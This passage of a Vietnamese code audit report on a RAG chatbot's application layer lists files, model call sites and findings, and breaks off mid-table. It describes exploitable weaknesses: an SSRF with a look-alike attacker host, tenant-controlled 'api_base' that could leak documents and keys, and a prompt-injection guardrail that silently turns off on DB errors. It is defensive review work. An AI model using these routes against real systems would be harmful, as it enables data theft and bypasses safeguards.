# R3b — ragbot: phần `application/` còn lại (126 tệp chưa ai đọc) · 23/11/2026

> **Phạm vi:** đúng danh sách `ghi-chu-goc-20261123/danh-sach/r3b.txt` (126 tệp, 19.907 dòng), bản chép `ragbot/src`.
> **Quy ước đường dẫn:** cột tệp ở mục 1 bỏ tiền tố `ragbot/application/`. Các trích khác tính từ `src/ragbot/` (ví dụ `interfaces/...`, `infrastructure/...`, `bootstrap.py`); `alembic/...`, `tests/...` tính từ gốc repo `ragbot/`.
> **Cách làm:** chỉ đọc bằng `cat -n`, `sed`, `grep`, `awk`. Không chạy Python, không chạy test, không đọc DB thật. Mọi "sẽ xảy ra" là suy từ code đã đọc.
> **Nhãn:** [đã đọc] = đã mở đúng các dòng đó; [mới nghi] = chưa đủ bằng chứng, luôn kèm cách kiểm; CHƯA ĐO = chưa ai chạy.
> **Tự khai một lỗi quy trình:** lúc đầu tôi ghi bản đồ importer vào một tệp nháp trong scratchpad của phiên (`usage.txt`), đọc xong thì xoá ngay. Ngoài tệp này không còn tệp nào do lượt này tạo; không đụng vào repo.
> **Đã tránh lặp:** đã đọc mục 0, 3, 5 của `PHAN-TICH-SAU-2-DU-AN-20261123.md` và lướt `r1-ingest.md`, `r2-query.md`. Lỗi trùng với H/M/L/R-xx được ghi rõ ở mục 3.2.

---

## 0. Tóm tắt (8 phát hiện mới nặng nhất, chi tiết ở mục 3)

1. **Thu hồi token dịch vụ không chạy được** [đã đọc; DB thật CHƯA ĐO]. `revoke_token` chèn `outbox` mà thiếu `record_tenant_id`, trong khi cột này `NOT NULL` và bảng có FORCE RLS. Cả transaction rollback, `revoked_at` không được ghi, API trả 500. Test tích hợp chỉ dùng mock. → R3B-01
2. **Không có trần token nào được thực thi trên đường chat stream; `monthly_token_cap` không được thực thi ở đâu cả** [đã đọc]. `check_token_cap` có 0 nơi gọi, preflight của router chỉ log, `token_budgets.hard_cap` chỉ để hiển thị. Hệ có 5 cơ chế ngân sách token song song. → R3B-02
3. **Circuit breaker LLM có thể kẹt ở HALF_OPEN tới khi restart** [đã đọc]. Chỉ cho 1 probe, không có hạn giờ. Probe gặp 429 hoặc bị huỷ thì không được ghi nhận, nên mọi lời gọi sau đó tới provider đó đều fast-fail. → R3B-03
4. **SSRF qua `validate_link`** [đã đọc]. Có cửa vào mới ngoài H5. URL chứa `goo.gl/` bị HEAD **trước** khi kiểm host. Host được so bằng chuỗi con (`google.com.attacker.tld` vẫn qua). GET đi theo redirect. Route `/validate-link` chỉ cần một JWT bất kỳ. → R3B-04
5. **`bot_model_bindings.extra_params` đổ thẳng vào kwargs của `litellm.acompletion`** [đã đọc đường dữ liệu]. Tenant admin (mức 80) đặt được `api_base`/`model` cho lời gọi LLM lúc nạp (VLM, narrate, contextualization; các bước này bật bằng cờ nền tảng). Hệ quả: toàn văn tài liệu, và có thể cả khoá API env của nền tảng [mới nghi], bị gửi tới host lạ. → R3B-05
6. **Phản hồi 👍/👎 của người dùng không bao giờ được lưu** [đã đọc]. Use case gọi repo với `tenant_id=` trong khi repo đòi keyword `record_tenant_id`. `TypeError` bị `except Exception` nuốt, API vẫn trả `ok`. Outbox `feedback.given.v1` không có consumer. → R3B-08
7. **Lớp guardrail regex lặng lẽ tắt khi DB lỗi** [đã đọc]. Tắt cả prompt-injection, PII, SQL injection và secret_leak. Loader trả RuleSet rỗng và cache 60 giây. `LocalGuardrail` chỉ lùi về luật mặc định khi `loader is None`, không lùi khi tập luật rỗng. Docstring khai ngược lại. → R3B-09
8. **Công cụ chống sửa `audit_log` báo sai** [đã đọc + mới nghi]. Lọc `since` hay phân trang thì dòng đầu luôn "mismatch". Hash JSON theo thứ tự alphabet, còn verifier đọc `jsonb::text` của Postgres [mới nghi về thứ tự khoá]. Chuỗi là SHA256 không khoá, trong khi docstring gọi là "HMAC-chain". → R3B-10

Ngoài ra lát này có nhiều "công tắc giả" có test xanh nhưng không gắn vào đường chạy: `crag_grader_provider`, `blocks_api_enabled`, `CitationPolicyService`, `persona_quality_gate`, `action_config_validator`, `check_token_cap`, `context_base` (vocab và superlative). Xem R3B-02, R3B-19, R3B-26, R3B-27.

---

## 1. Bảng mọi tệp (126/126)

Cột "Dùng ở đâu" ghi nơi import hoặc gọi **thật** đầu tiên (không tính dòng comment). "DEAD" là tệp 100% comment, có header "DEAD-CODE NOTICE 2026-06-03". Mọi tệp đều đã mở ✓.

### 1.1 `services/` (45)

| # | Tệp | Làm gì | Dùng ở đâu | Mở |
|---|---|---|---|---|
| 1 | services/notify_channel_resolver.py | Tìm kênh webhook cảnh báo theo thứ tự DB → env → None, cache Redis 60s | `bootstrap.py:33`; `infrastructure/notify/webhook_dispatcher.py:33` | ✓ |
| 2 | services/guardrail_rule_loader.py | Nạp luật regex từ `guardrail_rules`, tenant override luật nền, cache L1 60s, version = hash nội dung | `bootstrap.py:23`; `infrastructure/guardrails/local_guardrail.py:60,739,774,809` | ✓ |
| 3 | services/token_budget.py | `TokenBudgetPolicy`: kiểm và ghi quota token tháng qua `QuotaRepositoryPort` | `bootstrap.py:545,801` → `use_cases/answer_question.py:14` (chỉ POST /chat) | ✓ |
| 4 | services/content_type_router.py | Nhóm block theo loại và log histogram, không I/O | `services/document_service/ingest_helpers.py:116`, `ingest_phases.py:115`, `document_service/__init__.py:117` | ✓ |
| 5 | services/google_sheets_test_fetcher.py | DEAD: liệt kê tab Sheets (chỉ cho test) | không ai gọi | ✓ |
| 6 | services/jwt_token_service.py | Tạo, xoay, thu hồi, verify JWT dịch vụ HS256 có `ver`; bootstrap owner token | `interfaces/http/middlewares/tenant_context.py:24,118`; `interfaces/http/app.py:350`; `routes/test_chat/token_routes.py:33,71,103`; `test_chat/pages.py:176,184` | ✓ |
| 7 | services/tenant_rate_limiter.py | Rate limit tầng 1 theo tenant (Redis fixed-window), cờ bypass tenant/bot | `bootstrap.py:561`; `middlewares/tenant_context.py:229-238` | ✓ |
| 8 | services/ingest_quota_service.py | Quota số tài liệu/ngày theo tenant (`SELECT … FOR UPDATE`) | `interfaces/http/_ingest_quota_guard.py:54-63` (gọi từ `routes/documents.py:167`, `documents_stream_upload.py:257`); `test_chat/document_routes.py:320-325` | ✓ |
| 9 | services/bot_lifecycle_service.py | Purge bot: hard delete + audit + outbox cùng transaction, bust cache; purge tenant | `bootstrap.py:16`; `routes/admin_bots.py:14,140` | ✓ |
| 10 | services/audit_log_hasher.py | Hàm băm SHA256 cho chuỗi `audit_log` | `services/audit_verifier.py:28`; `infrastructure/repositories/audit_chain_writer.py:34` | ✓ |
| 11 | services/provider_key_resolver.py | Lấy API key nhà cung cấp: Redis (ciphertext) → bảng `api_keys` → env; `upsert_api_key` | `bootstrap.py:37`; `test_chat/admin_routes.py:147` | ✓ |
| 12 | services/ingest_idempotency_service.py | Idempotency-key cho upload BE-to-BE (`processing`/`done`/`failed`) | `bootstrap.py:818`; `routes/documents.py:31,133`; `workers/document_worker.py:725-806` | ✓ |
| 13 | services/sysprompt_assembler.py | Ghép sysprompt của chủ bot với luật nền `language_packs`, trừ các luật bot opt-out | `bootstrap.py:645`; `routes/chat_stream.py:280`; `chat_worker/pipeline.py:602-607`; `routes/admin_bots.py:229` | ✓ |
| 14 | services/error_notify_hook.py | Đẩy cảnh báo lỗi AI qua dispatcher (fire-and-forget) | `bootstrap.py:22`; `chat_worker/pipeline.py:663-664`; `workers/document_worker.py:753` | ✓ |
| 15 | services/step_tracker.py | Ghi `request_steps` theo node (từng dòng hoặc gom lô) | `chat_worker/pipeline.py:48,345`; `routes/chat_stream.py:176,213`; `document_worker.py:31,359`; `test_chat/chat_routes.py:372,912` | ✓ |
| 16 | services/structured_output_helper.py | `call_with_schema`: json_schema / json_object / tool / plain, sửa tối đa 1 lần | `services/slot_extractor.py:28`; `orchestration/query_graph.py:203` | ✓ |
| 17 | services/oos_template_resolver.py | Chuỗi 7 tầng tìm câu từ chối | `bootstrap.py:36`; `routes/chat_stream.py:266` (và worker, test_chat) | ✓ |
| 18 | services/tenant_guard.py | So khớp tenant | `use_cases/answer_question.py:13`; `use_cases/delete_document.py:150` | ✓ |
| 19 | services/action_config_validator.py | Kiểm hình dạng `bots.action_config` | **không ai gọi trong src**, chỉ `tests/unit/test_action_config_validator.py` | ✓ |
| 20 | services/tenant_token_meter.py | Đếm token tháng theo tenant (Redis hash + checkpoint DB); có `check_token_cap` | `bootstrap.py:564,587` → `infrastructure/llm/dynamic_litellm_router.py:503-560` (chỉ cộng dồn và log). **`check_token_cap` không ai gọi** | ✓ |
| 21 | services/ragas_metric_adapter.py | Stub chấm RAGAS (trả hằng số) | không ai gọi | ✓ |
| 22 | services/parsed_md_dump.py | Ghi `raw_content` của tài liệu ra `var/parsed_md/{tenant}/{doc}.md` | `routes/admin_documents_debug.py:35,143-153`; `test_chat/document_routes.py:437` | ✓ |
| 23 | services/google_link_service.py | Kiểm link Google, xem quyền truy cập, tải bản export | `workers/document_worker.py:27,455`; `test_chat/document_routes.py:14,201,213,223`; `test_chat/monitoring_routes.py:16,106` | ✓ |
| 24 | services/adaptive_rerank_weight.py | Trọng số RRF theo intent | `orchestration/nodes/retrieve.py:38-40,1136-1140` | ✓ |
| 25 | services/system_config_service.py | Đọc/ghi `system_config` + cache Redis; ghi thì kéo theo việc cắt lịch sử chat | 18 nơi trong `interfaces`/`orchestration`, ví dụ `bootstrap.py:41`, `document_worker.py:32`, `chat_worker/pipeline.py:337`, `routes/admin_notify.py:70` | ✓ |
| 26 | services/bot_management_service.py | CRUD bot + audit + outbox | `bootstrap.py:17`; `routes/admin_bots.py:17,53` | ✓ |
| 27 | services/vocabulary_expander.py | Bắt viết tắt / từ đồng nghĩa rồi ghi vào `state["context_base"]` | `orchestration/nodes/retrieve.py:57,815-822` (kết quả **không ai đọc**, R3B-26) | ✓ |
| 28 | services/language_pack_service.py | Đọc `language_packs` có cache, fallback i18n | `bootstrap.py:624` → oos resolver, sysprompt assembler (`bootstrap.py:637,647`) | ✓ |
| 29 | services/cost_cap_alerter.py | Chỉ log tenant vượt `quota_monthly_tokens` | `interfaces/http/embedded_workers.py:43,153-159` (dùng system factory) | ✓ |
| 30 | services/audit_verifier.py | Tính lại chuỗi băm `audit_log` theo tenant | `bootstrap.py:516`; `routes/admin_audit.py:116` | ✓ |
| 31 | services/idempotency.py | Dedupe bằng Redis SETNX | `bootstrap.py:26`; `use_cases/ingest_document.py:17,78` | ✓ |
| 32 | services/superlative_context_enricher.py | Regex "rẻ nhất/đắt nhất…", parse giá, xếp hạng rồi ghi vào `context_base` | `orchestration/nodes/retrieve.py:54,1974-1983` (kết quả **không ai đọc**); `query_graph.py:206,242` chỉ khởi tạo | ✓ |
| 33 | services/boilerplate_resolver.py | DEAD: chuỗi luật boilerplate | không ai gọi | ✓ |
| 34 | services/hallu_verifier.py | So bản nháp với model chính (speculative): shingle, số, cosine | `bootstrap.py:612`; `infrastructure/llm/speculative_router.py:53` (speculative mặc định OFF) | ✓ |
| 35 | services/ai_config_service.py | CRUD provider / model / binding / key, verify key, audit | `bootstrap.py:14`; `routes/admin_ai.py:24,57` | ✓ |
| 36 | services/tenant_analytics_service.py | Thống kê pass rate, cost, latency, drift từ `request_logs` | `routes/admin_analytics.py:29,146,440` | ✓ |
| 37 | services/faq_candidate_service.py | Gom cụm câu bị từ chối bằng embedding để gợi ý FAQ | `routes/admin_refuse_suggestions.py:23,170` | ✓ |
| 38 | services/crm_analytics_service.py | Dashboard CRM: token, latency, node, top câu, budget | `routes/crm.py:33,67` | ✓ |
| 39 | services/citation_policy.py | Bắt buộc có ≥1 citation | provider ở `bootstrap.py:544` nhưng **không ai lấy ra dùng** (grep `citation_policy()` = 0) | ✓ |
| 40 | services/persona_quality_gate.py | Audit sysprompt (quá dài, nhồi dữ liệu, chỉ thị mâu thuẫn) | **không ai gọi trong src**, chỉ `tests/unit/test_persona_quality_gate.py` | ✓ |
| 41 | services/heuristic_intent_classifier.py | Regex intent tầng 1 trước LLM | `orchestration/nodes/understand.py:24,123-127` | ✓ |
| 42 | services/retry_policy.py | `retry_with_backoff` + state machine `CircuitBreaker` | 19 nơi, ví dụ breaker LLM `dynamic_litellm_router.py:456-470`, `ports/circuit_breaker_port.py:25`, `infrastructure/reranker/jina_reranker.py:26` | ✓ |
| 43 | services/tenant_config_cache.py | Cache cấu hình runtime của tenant (bypass, rate, cap, CORS) | `bootstrap.py:42`; `middlewares/cors_per_tenant.py:45`; `tenant_context.py:218`; `routes/admin_tenant_policy.py:151` | ✓ |
| 44 | services/webhook_secret_rotation.py | Secret HMAC theo (tenant, webhook) có phiên bản, lưu scrypt | `routes/admin_webhooks.py:46,142,215` | ✓ |
| 45 | services/narrate_service.py | Điều phối narrate-then-embed (giữ cả nội dung gốc) | `services/narrate_dispatch.py:46`; `routes/sync.py:492`; `document_worker.py:626` | ✓ |

### 1.2 `dto/` (8)

| # | Tệp | Làm gì | Dùng ở đâu | Mở |
|---|---|---|---|---|
| 46 | dto/bot_config.py | `BotConfig`, `BotSettingOptions`, `RerankIntentWhitelist` | `services/bot_registry_service.py:35`; `bot_management_service.py:20`; `infrastructure/repositories/bot_repository.py:29` | ✓ |
| 47 | dto/notify_channel.py | `NotifyChannelConfig` (có `webhook_key`) + `mask_for_log` | `notify_channel_resolver.py:19`; `webhook_dispatcher.py:32`; `routes/admin_notify.py:23` | ✓ |
| 48 | dto/chat_payload.py | Schema sự kiện `chat.received.v1` | `chat_worker/pipeline.py:21,145` | ✓ |
| 49 | dto/chat_dto.py | DTO chat | `use_cases/get_job_status.py:7`; `answer_question.py:11`. `AnswerDTO`, `CitationDTO`, `MessageDTO`, `ConversationHistoryDTO` không ai dùng | ✓ |
| 50 | dto/block.py | `Block` + `from_chunk_dict` (Blocks API) | chỉ re-export ở `dto/__init__.py:12`; **`from_chunk_dict` không ai gọi** | ✓ |
| 51 | dto/ai_specs.py | `LLMSpec` (+`to_litellm_kwargs`), `EmbeddingSpec`, `RerankerSpec` | 39 nơi; `to_litellm_kwargs` ở `dynamic_litellm_router.py:1198,1338` | ✓ |
| 52 | dto/model_runtime.py | `ModelRuntimeConfig`, `ProviderRuntime` (giữ api_key dạng rõ), `mask()` | `model_resolver/_helpers.py:27`; `_binding_mixin.py:24`; `service.py:27` | ✓ |
| 53 | dto/document_dto.py | DTO tài liệu | `use_cases/ingest_document.py:16`; `delete_document.py:10` | ✓ |

### 1.3 `ports/` (52)

"Không ai import" ở đây nghĩa là không có import thật nào. Các registry tương ứng đều mang header DEAD-CODE (đã mở đầu tệp registry để kiểm).

| # | Tệp | Làm gì | Dùng ở đâu | Mở |
|---|---|---|---|---|
| 54 | ports/guardrail_port.py | `GuardrailPort`, `GuardrailHit`, `GuardrailBlocked` | 13 nơi; `ports/__init__.py:15`; `conversation_state_port.py:47` | ✓ |
| 55 | ports/outbox_port.py | `OutboxRecord` (`record_tenant_id: UUID`), repo/publisher port | `infrastructure/repositories/outbox_repository.py:28`; `workers/outbox_publisher.py:37` | ✓ |
| 56 | ports/ai_config_port.py | DTO hàng Provider/Model/Binding/PromptTemplate + port repo | 13 nơi; `ai_config_service.py:19`; `model_resolver/_helpers.py:35`; `_cache_mixin.py:32` | ✓ |
| 57 | ports/proposition_decomposer_port.py | Tách mệnh đề | không ai import (`shared/proposition_llm.py:67` comment, DEAD) | ✓ |
| 58 | ports/reranker_port.py | `RerankerPort` | `services/reranker_resolver.py:43`; `ports/__init__.py:32` | ✓ |
| 59 | ports/embedding_port.py | `EmbeddingPort` | 9 nơi; `hallu_verifier.py:43`; `faq_candidate_service.py:42` | ✓ |
| 60 | ports/hyde_port.py | HyDE | không ai import (`infrastructure/hyde/registry.py` DEAD) | ✓ |
| 61 | ports/tool_client_port.py | Tool client / MCP | không ai import (`infrastructure/tools/registry.py` DEAD) | ✓ |
| 62 | ports/secrets_port.py | `SecretsPort.resolve/encrypt` | `provider_key_resolver.py:28`; `_cache_mixin.py:40`; `model_resolver/service.py:43` | ✓ |
| 63 | ports/multi_vector_embed_port.py | Multi-vector | không ai import (`multi_vector_registry.py` DEAD) | ✓ |
| 64 | ports/entity_extractor_port.py | NER phía câu hỏi | `services/multi_query_expansion.py:56`; `infrastructure/entity_extractor/registry.py:30` | ✓ |
| 65 | ports/repository_ports.py | Port UoW / Conversation / Document / Bot / Job / Quota | 12 nơi; `token_budget.py:5`; `bot_registry_service.py:36`; `ingest_document.py:25` | ✓ |
| 66 | ports/reranker_resolver_port.py | Resolve reranker theo bot (chỉ có `record_bot_id`) | không ai import (`RerankerResolver` khớp theo cấu trúc) | ✓ |
| 67 | ports/metrics_port.py | `MetricsPort` | `tenant_rate_limiter.py:40`; `step_tracker.py:21` | ✓ |
| 68 | ports/source_validator_port.py | Allow-list nguồn (rỗng nghĩa là cho tất cả) | `infrastructure/safety/registry.py:41` | ✓ |
| 69 | ports/pii_port.py | PII async (bản cũ) | `infrastructure/pii/regex_pii_redactor.py:11`; `ports/__init__.py:23` | ✓ |
| 70 | ports/bus_port.py | `EventBusPort` | `infrastructure/db/uow.py:14`; `workers/outbox_publisher.py:36` | ✓ |
| 71 | ports/system_config_reader_port.py | Đọc `system_config` | `model_resolver/service.py:44` | ✓ |
| 72 | ports/crag_grader_port.py | Hợp đồng grader; **bắt buộc fail-open 1.0** | `services/crag_grader/registry.py:37` (registry không được gọi lúc chạy) | ✓ |
| 73 | ports/narrate_port.py | Narrate | `narrate_service.py:43`; `infrastructure/narrate/registry.py:19` | ✓ |
| 74 | ports/cache_port.py | `CachePort` + hàm dựng khoá cache | 9 nơi; `idempotency.py:8`; `_cache_mixin.py:39`; `_binding_mixin.py:39` | ✓ |
| 75 | ports/audit_logger_port.py | Ghi audit pipeline | `orchestration/query_graph.py:18` | ✓ |
| 76 | ports/document_parser_port.py | Parser tài liệu | `infrastructure/parser/registry.py:40`; `kreuzberg_markdown_parser.py:40` | ✓ |
| 77 | ports/token_ledger_port.py | Sổ token, fire-and-forget | 7 nơi; `dynamic_litellm_router.py:34`; `jina_reranker.py:25`; `jina_embedder.py:37` | ✓ |
| 78 | ports/metadata_filter_port.py | Pre-filter metadata | `infrastructure/metadata_filter/registry.py:31` | ✓ |
| 79 | ports/rate_limiter_port.py | Rate limit tầng 2 (sliding) | `infrastructure/rate_limiter/registry.py:16`; `sliding_window.py:47`; `in_memory.py:15` | ✓ |
| 80 | ports/sanitizer_port.py | Sanitizer Tier-0 | `infrastructure/safety/registry.py:40`; `sanitizer.py:56`; `null_sanitizer.py:12` | ✓ |
| 81 | ports/convo_summary_port.py | Tóm tắt hội thoại | không ai import (registry DEAD) | ✓ |
| 82 | ports/tenant_model_tier_port.py | Tier model theo tenant | không ai import (registry DEAD) | ✓ |
| 83 | ports/pii_redactor_port.py | PII sync (registry mới) | `infrastructure/pii/registry.py:20`; `shared/pii_universal.py:29` | ✓ |
| 84 | ports/language_pack_port.py | Language pack | `language_pack_service.py:33`; `multi_query_expansion.py:57` | ✓ |
| 85 | ports/lexical_retrieval_port.py | BM25/tsvector; **chỉ có `record_bot_id`, không có tenant** | `infrastructure/retrieval/lexical_registry.py:27` | ✓ |
| 86 | ports/notify_channel_port.py | Thông báo vận hành | `infrastructure/notify/webhook_notifier.py:27` | ✓ |
| 87 | ports/doc_profile_port.py | Profile tài liệu | `infrastructure/doc_profile/registry.py:20` | ✓ |
| 88 | ports/chunk_quality_port.py | Chấm chất lượng chunk | `shared/chunk_quality.py:38` | ✓ |
| 89 | ports/llm_port.py | `LLMPort`, `LLMMessage`, `LLMResponse` | 11 nơi; `services/hyde_generator.py:44` | ✓ |
| 90 | ports/retrieval_fallback_port.py | Truy hồi nhiều tầng | `infrastructure/retrieval_fallback/registry.py:39` | ✓ |
| 91 | ports/text_normalizer_port.py | Khôi phục dấu | không ai import (registry DEAD) | ✓ |
| 92 | ports/ocr_port.py | OCR / parse | `infrastructure/ocr/kreuzberg_parser.py:35`; `docling_parser.py:18` | ✓ |
| 93 | ports/sentence_similarity_port.py | Tìm ranh giới cho semantic chunking | không ai import (registry DEAD) | ✓ |
| 94 | ports/strategy_ports.py | Chọn model / prompt / chunking / reranker / embedding | `infrastructure/chunking_strategy/registry.py:26`; `rule_resolver.py:31` | ✓ |
| 95 | ports/tokenizer_port.py | Tokenizer | không ai import (registry DEAD) | ✓ |
| 96 | ports/conversation_state_port.py | State hội thoại (`load_state` không có tham số tenant) | `infrastructure/conversation_state/registry.py:16`; `jsonb_conversation_state.py:42` | ✓ |
| 97 | ports/self_rag_router_port.py | Bỏ qua bước retrieve | không ai import (registry DEAD) | ✓ |
| 98 | ports/language_pack_repository_port.py | Đọc bảng `language_packs` | `language_pack_service.py:34` | ✓ |
| 99 | ports/response_mode_port.py | `ResponseDeliveryPort` | không ai import (delivery khớp theo cấu trúc) | ✓ |
| 100 | ports/embedding_text_port.py | Chiến lược dựng text để embed | `infrastructure/embedding_text/registry.py:31` | ✓ |
| 101 | ports/proximity_cache_port.py | Cache gần đúng ("không có tenant trong port") | không ai import (registry DEAD) | ✓ |
| 102 | ports/embedder_port.py | Embedder tối giản | không ai import (chỉ có trong comment) | ✓ |
| 103 | ports/circuit_breaker_port.py | Breaker theo tài nguyên | `infrastructure/resilience/registry.py:39`; `failover_orchestrator.py:47` | ✓ |
| 104 | ports/vector_store_port.py | `hybrid_search(tenant, bot, corpus_version, emb_version)`, **không có ACL hay ngày hiệu lực** | `use_cases/rechunk_document.py:25`; `delete_document.py:22`; `ports/__init__.py:40` | ✓ |
| 105 | ports/cag_port.py | CAG | không ai import (CAG registry DEAD; `cag_service.py:71` comment) | ✓ |

### 1.4 `events/`, `commands/`, `use_cases/`, `queries/` (7)

| # | Tệp | Làm gì | Dùng ở đâu | Mở |
|---|---|---|---|---|
| 106 | events/chat_completed.py | `ChatHookRegistry` 2 pha (db, post_commit), nuốt mọi lỗi hook | `bootstrap.py:13`; `infrastructure/chat_hooks/token_usage_db_hook.py:11`; `token_usage_redis_hook.py:10`; `chat_worker/callbacks.py:274-278` | ✓ |
| 107 | commands/document_commands.py | Lệnh ingest / delete / rechunk / reindex | `use_cases/delete_document.py:9`; `ingest_document.py:15`; `rechunk_document.py:10` | ✓ |
| 108 | commands/chat_commands.py | `AnswerQuestionCommand`, `GiveFeedbackCommand` | `use_cases/answer_question.py:10`; `give_feedback.py:16`; `routes/chat.py:124` | ✓ |
| 109 | use_cases/delete_document.py | Xoá vector, archive tài liệu, outbox, purge stats | `bootstrap.py:48`; `routes/documents.py:205` | ✓ |
| 110 | use_cases/give_feedback.py | Ghi feedback vào `request_logs` + outbox | `bootstrap.py:50,846-850`; `routes/chat.py:104,136` | ✓ |
| 111 | use_cases/get_job_status.py | Đọc trạng thái job theo tenant | `bootstrap.py:49,845`; `routes/jobs.py:19` | ✓ |
| 112 | queries/chat_queries.py | Query DTO | `use_cases/get_job_status.py:8`; `routes/jobs.py:9` | ✓ |

### 1.5 Gói con (14)

| # | Tệp | Làm gì | Dùng ở đâu | Mở |
|---|---|---|---|---|
| 113 | services/crag_grader/batch_grader.py | Chấm toàn bộ chunk trong 1 lời gọi; lỗi thì cho tất cả 1.0 | `crag_grader/registry.py:30`. `crag_grader_factory` (`bootstrap.py:435`) **không ai gọi** | ✓ |
| 114 | services/crag_grader/per_chunk_grader.py | Chấm từng chunk; lỗi thì cho 1.0 | `registry.py:32` (không chạy) | ✓ |
| 115 | services/crag_grader/null_grader.py | Mọi chunk 1.0 | `registry.py:31` (không chạy) | ✓ |
| 116 | services/narrate/table_narrator.py | Đọc bảng markdown thành câu, theo luật | chỉ `narrate/__init__.py:19`; không ai gọi | ✓ |
| 117 | services/narrate/formula_narrator.py | Dùng LLM mô tả LaTeX | chỉ `narrate/__init__.py:15`; không ai gọi | ✓ |
| 118 | services/model_resolver/_cache_mixin.py | Cache L1/L2 của resolver, `bootstrap_cache`, `invalidate` | `model_resolver/service.py:91` | ✓ |
| 119 | services/model_resolver/_binding_mixin.py | Binding → spec/runtime, A/B, fallback hop, resolve secret | `model_resolver/service.py:92` | ✓ |
| 120 | services/multi_agent_review/parser.py | DEAD | không ai gọi | ✓ |
| 121 | services/multi_agent_review/prompts.py | DEAD | không ai gọi | ✓ |
| 122 | services/multi_agent_review/orchestrator.py | DEAD | không ai gọi | ✓ |
| 123 | services/multi_agent_review/litellm_adapter.py | DEAD (gọi `litellm.acompletion` thẳng, đi vòng router) | không ai gọi | ✓ |
| 124 | services/multi_agent_review/agent_port.py | DEAD | không ai gọi | ✓ |
| 125 | services/multi_agent_review/agents/auditor_agent.py | DEAD | không ai gọi | ✓ |
| 126 | services/multi_agent_review/agents/specialist_agent.py | DEAD | không ai gọi | ✓ |

**Đếm nhanh:**
- 9 tệp hoàn toàn DEAD: #5, #33, #120–126.
- 15 port không ai import.
- 11 thành phần có mã chạy được nhưng không gắn vào đường chạy: #19, #20 (`check_token_cap`), #21, #39, #40, #50 (`from_chunk_dict`), #113–117.

---

## 2. Điểm chạm model

Lát này phần lớn là hạ tầng nên ít nơi gọi model. Đếm theo cách của mục 3.1 bản phân tích: một nơi gọi, một mục đích.

| # | file:line | Loại | Mục đích | Vào → Ra | Lỗi thì sao | Mới / đã biết |
|---|---|---|---|---|---|---|
| N1 | `services/faq_candidate_service.py:161-165` | Embedding (`EmbeddingPort.embed_batch`) | Gom cụm câu bị từ chối để gợi ý FAQ cho admin | **Mọi** câu hỏi người dùng bị từ chối kể từ `since`: không LIMIT (`:319-341`), không che PII, ghép từ `messages.content` → vector → cụm | Lỗi embed ném lên route; lệch số vector thì `RuntimeError` (`:166-170`, tốt) | **Mới** (đường admin; R1/R2 không đếm). Dữ liệu người dùng đi ra nhà cung cấp embedding |
| N2 | `services/ai_config_service.py:110-144` | Reranker API (Jina) | Kiểm khoá API khi `add_key`/`verify_key` | `"test"` + doc `"ping"` → status | Trả `(False, status, detail)` | **Mới**, không chứa dữ liệu khách. Route bị RBAC từ chối mặc định (R3B-36) |
| N3 | `services/hallu_verifier.py:293-297` | Embedding | Cosine giữa bản nháp và model chính (speculative) | 2 đoạn text → 2 vector | Lỗi ném lên router speculative | Đã biết (R2 #19). Lưu ý: nó so **với một LLM khác**, không so với bằng chứng |
| N4 | `services/structured_output_helper.py:437` | LLM (litellm thẳng) | Hàm gốc cho #1, #12, #13, #18 của R2 | messages + schema → Pydantic hoặc `None` | **Mọi lỗi provider thành `None`** (`:438-444`), không có `degraded`; content rỗng thì lấy `reasoning_content` | Hàm gốc, không đếm riêng; hành vi mới, xem R3B-28 |
| N5 | `services/narrate_service.py:166` | LLM (qua `NarrateServicePort`) | Narrate bảng / công thức / ảnh lúc nạp | block → câu mô tả để embed | Ở tầng này không bắt lỗi (docstring khai có bắt) | Đã biết (R1, narrate). Cờ mặc định OFF |
| N6 | `services/crag_grader/batch_grader.py:151`, `per_chunk_grader.py:99` | LLM (structured) | Chấm liên quan | câu + chunk → yes/partial/no | Lỗi thì mọi chunk 1.0 | **Không chạy** (factory 0 caller); grade node dùng logic inline (R2 #12) |
| N7 | `services/narrate/formula_narrator.py:208` | LLM | Mô tả LaTeX | latex → câu | trả latex | Không chạy (0 caller) |
| N8 | `services/multi_agent_review/*` | LLM (7 agent) | Review artefact | — | — | DEAD |

**Điểm quyết định mới, không phải lời gọi model:**
- `services/model_resolver/_binding_mixin.py:339-350` + `dto/ai_specs.py:49-57`: `extra_params` của binding **thay được bất kỳ kwarg nào** của lời gọi LLM theo đường `LLMSpec` (dùng lúc nạp, contextualization). Xem R3B-05.
- `services/heuristic_intent_classifier.py:229-242`: regex quyết định thay LLM cho greeting/chitchat (mức STRONG). Đúng hướng "luật trước".
- `services/model_resolver/_binding_mixin.py:297-320`: A/B chọn variant theo hash `conversation_id`, trọng số không được chuẩn hoá (R3B-31).

---

## 3. Lỗi và rủi ro

### 3.1 Mới

| ID | Mức | file:line | Kịch bản hỏng | Test âm (đỏ trên bản hiện tại, xanh khi sửa) | Nhãn / cách kiểm |
|---|---|---|---|---|---|
| R3B-01 | **Cao** nếu DB prod khớp baseline (CHƯA ĐO) | `services/jwt_token_service.py:342-383` (INSERT `outbox` không có `record_tenant_id`); `alembic/squashed_baseline.sql:557-575` (`record_tenant_id uuid NOT NULL`, FORCE RLS), `:1495` (policy WITH CHECK theo `app.tenant_id`) | Admin bấm thu hồi token bị lộ (`DELETE /test/tokens/{name}`). `UPDATE api_tokens` và `INSERT outbox` nằm cùng session; INSERT vi phạm NOT NULL nên cả transaction rollback. `revoked_at` vẫn NULL, token bị lộ vẫn dùng được, API trả 500. Test chỉ mock (`tests/integration/test_token_crud_audit_emit.py:16,135-146`) | Trên PG thật: `create_token("x")` → `revoke_token("x")` trả True, `api_tokens.revoked_at` khác NULL, `verify_token(old)` là `None` | [đã đọc]. Kiểm: `\d outbox` trên DB prod; chạy test trên PG tạm |
| R3B-02 | **Cao** (tiền, hạn mức) | `services/tenant_token_meter.py:276-311` (`check_token_cap`: grep src = 0 nơi gọi, chỉ có `tests/unit/test_tenant_token_meter.py`); `infrastructure/llm/dynamic_litellm_router.py:530-560` (preflight chỉ `logger.debug`); `services/crm_analytics_service.py:225-268` (`token_budgets.hard_cap` chỉ hiển thị; grep `hard_cap` không có nơi nào khác); `services/token_budget.py` chỉ chạy ở `answer_question.py` | Admin đặt `tenants.monthly_token_cap=0` để khoá tenant lạm dụng (docstring `:11` hứa "block immediately") → không có hiệu lực. Đặt `token_budgets.hard_cap=true` cũng không chặn. Trên `/chat/stream` không có trần nào (mở rộng M29). Có 5 nguồn ngân sách: `quotas`, `tenants.monthly_token_cap`, `tenants.quota_monthly_tokens` (`cost_cap_alerter.py:143`), `token_budgets`, `bots.tokens_used/extra_max_tokens` | Tenant có `monthly_token_cap=0` gọi POST `/chat` và `/chat/stream` → 429 trước khi gọi 